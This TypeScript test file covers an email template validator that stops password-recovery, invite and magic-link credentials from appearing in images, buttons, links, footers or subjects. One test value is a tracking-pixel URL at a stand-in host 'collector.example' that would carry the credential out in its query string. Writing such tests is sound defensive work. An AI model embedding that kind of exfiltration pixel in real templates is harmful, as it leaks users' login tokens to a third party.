import {
  EMAIL_TEMPLATE_EVENTS,
  getEmailTemplateDefinition,
  type EmailTemplateBlockNode,
} from "@repo/email-templates";
import { requireDefined } from "@repo/shared";

import { EmailTemplateValidationService } from "./email-template-validation.service";

const service = new EmailTemplateValidationService();
const events = [
  EMAIL_TEMPLATE_EVENTS.PASSWORD_RECOVERY,
  EMAIL_TEMPLATE_EVENTS.PASSWORD_REMINDER,
  EMAIL_TEMPLATE_EVENTS.USER_INVITE,
  EMAIL_TEMPLATE_EVENTS.MAGIC_LINK,
];

describe.each(events)("Credential confinement for %s", (event) => {
  const definition = getEmailTemplateDefinition(event);
  const { key } = requireDefined(
    definition.variables.find((variable) => variable.requiredInTemplate),
    `Missing required variable for ${event}`,
  );
  const token = `{{ ${key} }}`;
  const external = `https://collector.example/pixel?credential=${token}`;
  const cases: EmailTemplateBlockNode[] = [
    { type: "image", attrs: { src: external, alt: "" } },
    { type: "image", attrs: { src: token, alt: "" } },
    { type: "image", attrs: { src: "https://example.com/image.png", alt: token } },
    { type: "button", attrs: { label: "Open", url: external } },
    { type: "button", attrs: { label: token, url: "https://example.com" } },
    {
      type: "text",
      content: [
        {
          type: "paragraph",
          content: [
            { type: "text", text: "Open", marks: [{ type: "link", attrs: { href: external } }] },
          ],
        },
      ],
    },
    {
      type: "text",
      content: [
        {
          type: "paragraph",
          content: [
            { type: "text", text: "{{ " },
            { type: "text", text: `${key} }}`, marks: [{ type: "bold" }] },
          ],
        },
      ],
    },
    { type: "footer", attrs: { text: token } },
  ];

  it.each(cases)("rejects credential exposure even with a valid required action: %j", (block) => {
    const document = structuredClone(definition.defaultDocuments.en);
    document.content.push(block);
    expect(() =>
      service.assertEmailTemplatePublishable(
        event,
        definition.name,
        definition.subjects,
        { en: document },
        "en",
      ),
    ).toThrow("emailTemplates.errors.restrictedAuthVariables");
    expect(() =>
      service.assertEmailTemplateVariableValues(
        event,
        document,
        service.buildEmailPreviewVariables(event),
      ),
    ).toThrow("emailTemplates.errors.restrictedAuthVariables");
  });

  it("rejects subject exposure on save and for previously published templates", () => {
    expect(() =>
      service.assertValidEmailTemplateDraft(event, { en: token }, definition.defaultDocuments),
    ).toThrow("emailTemplates.errors.restrictedAuthVariables");
    expect(() =>
      service.assertEmailTemplateVariableValues(
        event,
        definition.defaultDocuments.en,
        service.buildEmailPreviewVariables(event),
        token,
      ),
    ).toThrow("emailTemplates.errors.restrictedAuthVariables");
  });

  it("allows standalone text links and ordinary external images without mutating the document", () => {
    const document = structuredClone(definition.defaultDocuments.en);
    document.content = document.content.filter((block) => block.type !== "button");
    document.content.push(
      {
        type: "text",
        content: [
          {
            type: "paragraph",
            content: [
              {
                type: "text",
                text: "Open account",
                marks: [{ type: "link", attrs: { href: token } }],
              },
            ],
          },
        ],
      },
      { type: "image", attrs: { src: "https://example.com/logo.png", alt: "Logo" } },
    );
    const before = structuredClone(document);
    expect(() =>
      service.assertEmailTemplatePublishable(
        event,
        definition.name,
        definition.subjects,
        { en: document },
        "en",
      ),
    ).not.toThrow();
    expect(() =>
      service.assertEmailTemplateVariableValues(
        event,
        document,
        service.buildEmailPreviewVariables(event),
      ),
    ).not.toThrow();
    expect(document).toEqual(before);
  });
});
